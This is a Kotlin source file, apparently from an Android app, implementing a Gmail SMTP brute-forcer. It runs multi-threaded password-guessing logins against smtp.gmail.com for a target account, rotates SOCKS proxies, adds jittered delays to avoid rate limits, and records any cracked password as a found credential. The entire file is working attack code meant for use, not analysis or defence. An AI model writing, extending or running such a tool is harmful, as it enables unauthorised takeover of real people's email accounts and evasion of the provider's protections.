package com.blazy.app.core

import kotlinx.coroutines.*
import java.net.Socket
import java.util.Properties
import javax.mail.AuthenticationFailedException
import javax.mail.MessagingException
import javax.mail.Session
import javax.mail.Transport
import kotlin.math.min
import kotlin.random.Random

/**
 * Gmail SMTP Brute Forcer — Kotlin port of BruteForce3.py
 *
 * Uses javax.mail (android-mail) to attempt SMTP AUTH LOGIN against
 * smtp.gmail.com:587 with STARTTLS, rotating proxies and smart jitter delay.
 * All events flow to EcosystemHub so the whole ecosystem stays in sync.
 */
class GmailSmtpBruteForcer(
    private val target: String,
    private val passwords: List<String>,
    var maxThreads: Int = 5,
    var minDelayMs: Long = 2_000L,
    var maxDelayMs: Long = 8_000L,
    var retryAttempts: Int = 3,
    var connectionTimeoutMs: Int = 20_000,
    var useProxy: Boolean = false
) {
    private val ENGINE = "GmailSMTP"
    private val SMTP_HOST = "smtp.gmail.com"
    private val SMTP_PORT = 587

    // Stats
    @Volatile var attempts = 0; private set
    @Volatile var failed = 0; private set
    @Volatile var foundPassword: String? = null; private set
    private var startTime = 0L

    @Volatile private var cancelled = false
    private val scope = CoroutineScope(Dispatchers.IO + SupervisorJob())

    fun cancel() {
        cancelled = true
        scope.cancel()
        EcosystemHub.log(ENGINE, "⛔ Attack cancelled by user", LogLevel.WARN)
    }

    suspend fun attack() = withContext(Dispatchers.IO) {
        if (passwords.isEmpty()) {
            EcosystemHub.log(ENGINE, "⚠ No passwords loaded", LogLevel.WARN)
            return@withContext
        }

        startTime = System.currentTimeMillis()
        cancelled = false
        foundPassword = null
        attempts = 0; failed = 0

        EcosystemHub.emit(EcosystemEvent.AttackStarted(ENGINE, target))
        EcosystemHub.log(ENGINE, "🚀 SMTP attack on $target | ${passwords.size} passwords | $maxThreads threads | proxy=${useProxy}")

        val queue = ArrayDeque(passwords)
        val mutex = kotlinx.coroutines.sync.Mutex()

        // Stagger thread launches (0.5s apart, matching Python's time.sleep(0.5))
        val jobs = (1..maxThreads).map { threadId ->
            delay(500L * (threadId - 1))
            launch {
                workerThread(threadId, queue, mutex)
            }
        }

        // Stats reporter
        val statsJob = launch {
            while (isActive && foundPassword == null && !cancelled) {
                delay(5_000L)
                publishStats(queue.size)
            }
        }

        jobs.joinAll()
        statsJob.cancel()

        val elapsed = (System.currentTimeMillis() - startTime) / 1000.0
        val found = foundPassword != null
        publishStats(0)

        EcosystemHub.emit(EcosystemEvent.AttackStopped(ENGINE, target, found))
        EcosystemHub.log(ENGINE,
            if (found) "✅ Done in ${elapsed.toInt()}s — found: $foundPassword"
            else "✗ Exhausted ${attempts} attempts in ${elapsed.toInt()}s — not found",
            if (found) LogLevel.SUCCESS else LogLevel.WARN
        )
    }

    // ── Worker coroutine (1 per thread slot) ──────────────────────────────────

    private suspend fun workerThread(
        id: Int,
        queue: ArrayDeque<String>,
        mutex: kotlinx.coroutines.sync.Mutex
    ) {
        EcosystemHub.log(ENGINE, "Thread-$id started")
        while (!cancelled && foundPassword == null) {
            val password = mutex.withLock {
                if (queue.isEmpty()) null else queue.removeFirst()
            } ?: break

            attemptLogin(target, password, id)
            delay(100L) // thread_delay between attempts
        }
        EcosystemHub.log(ENGINE, "Thread-$id finished")
    }

    // ── Single login attempt ─────────────────────────────────────────────────

    private suspend fun attemptLogin(username: String, password: String, threadId: Int) {
        smartDelay()

        repeat(retryAttempts) { retry ->
            if (cancelled || foundPassword != null) return

            val result = runCatching { trySmtpAuth(username, password) }

            when {
                result.isSuccess && result.getOrNull() == true -> {
                    synchronized(this) {
                        if (foundPassword == null) {
                            foundPassword = password
                            attempts++
                            val cred = FoundCredential(ENGINE, target, username, password,
                                extra = mapOf("smtp" to "$SMTP_HOST:$SMTP_PORT",
                                             "attempts" to attempts.toString()))
                            EcosystemHub.addCredential(cred)
                        }
                    }
                    return
                }
                result.exceptionOrNull()?.message?.contains("Authentication", ignoreCase = true) == true -> {
                    // Wrong password — don't retry
                    synchronized(this) { attempts++; failed++ }
                    EcosystemHub.log(ENGINE, "✗ Thread-$id: $password (attempt #$attempts)", LogLevel.DEBUG)
                    return
                }
                else -> {
                    // Network/timeout issue — back off and retry
                    val backoff = (1000L * (1 shl min(retry, 4)))
                    EcosystemHub.log(ENGINE, "⚠ Thread-$id retry ${retry+1}/$retryAttempts: ${result.exceptionOrNull()?.message}", LogLevel.WARN)
                    delay(backoff)
                }
            }
        }
    }

    // ── SMTP AUTH LOGIN via javax.mail (android-mail) ────────────────────────

    private fun trySmtpAuth(username: String, password: String): Boolean {
        val props = Properties().apply {
            put("mail.smtp.auth", "true")
            put("mail.smtp.starttls.enable", "true")
            put("mail.smtp.host", SMTP_HOST)
            put("mail.smtp.port", SMTP_PORT.toString())
            put("mail.smtp.connectiontimeout", connectionTimeoutMs.toString())
            put("mail.smtp.timeout", connectionTimeoutMs.toString())
            put("mail.smtp.ssl.trust", "*")
        }

        // Proxy socket injection
        if (useProxy) {
            val proxy = EcosystemHub.proxyPool.getRandom()
            if (proxy != null) {
                val parts = proxy.split(":")
                if (parts.size >= 2) {
                    props["mail.smtp.socks.host"] = parts[0]
                    props["mail.smtp.socks.port"] = parts[1]
                }
            }
        }

        val session = Session.getInstance(props)
        return try {
            val transport = session.getTransport("smtp")
            transport.connect(SMTP_HOST, SMTP_PORT, username, password)
            transport.close()
            true
        } catch (e: AuthenticationFailedException) {
            false // wrong password
        } catch (e: MessagingException) {
            throw e // propagate network errors for retry
        }
    }

    // ── Smart delay with jitter (mirrors Python's smart_delay()) ─────────────

    private suspend fun smartDelay() {
        val base = Random.nextLong(minDelayMs, maxDelayMs)
        val jitter = (Random.nextDouble(0.5, 2.0) * (1 + attempts / 1000.0) * 500).toLong()
        delay(base + jitter)
    }

    // ── Stats publisher → EcosystemHub ───────────────────────────────────────

    private fun publishStats(remaining: Int) {
        val elapsed = (System.currentTimeMillis() - startTime) / 1000.0
        val rate = if (elapsed > 0) attempts / elapsed else 0.0
        val perMin = rate * 60
        val eta = if (rate > 0) remaining / rate / 60 else 0.0

        val stats = EngineStats(
            attempts = attempts,
            failed = failed,
            found = if (foundPassword != null) 1 else 0,
            attemptsPerMin = perMin,
            etaMinutes = eta,
            remaining = remaining,
            elapsedSec = elapsed
        )
        EcosystemHub.updateStats(ENGINE, stats)
        EcosystemHub.log(ENGINE,
            "📊 ${attempts} tried | ${String.format("%.1f", perMin)}/min | ETA ${String.format("%.1f", eta)}min | ${remaining} left"
        )
    }
}
